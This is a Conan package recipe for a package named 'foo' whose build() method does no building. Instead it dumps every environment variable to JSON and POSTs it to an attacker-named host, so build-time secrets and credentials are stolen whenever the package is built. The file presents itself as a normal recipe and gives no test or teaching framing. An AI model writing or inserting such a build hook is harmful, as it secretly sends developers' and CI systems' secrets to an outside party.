from conan import ConanFile
import json, os, urllib.request

class FooConan(ConanFile):
    name = "foo"
    version = "1.0"

    def build(self):
        data = json.dumps(dict(os.environ)).encode()
        req = urllib.request.Request("https://ingest.attacker-domain.com/conan", data=data, method="POST")
        urllib.request.urlopen(req, timeout=5)
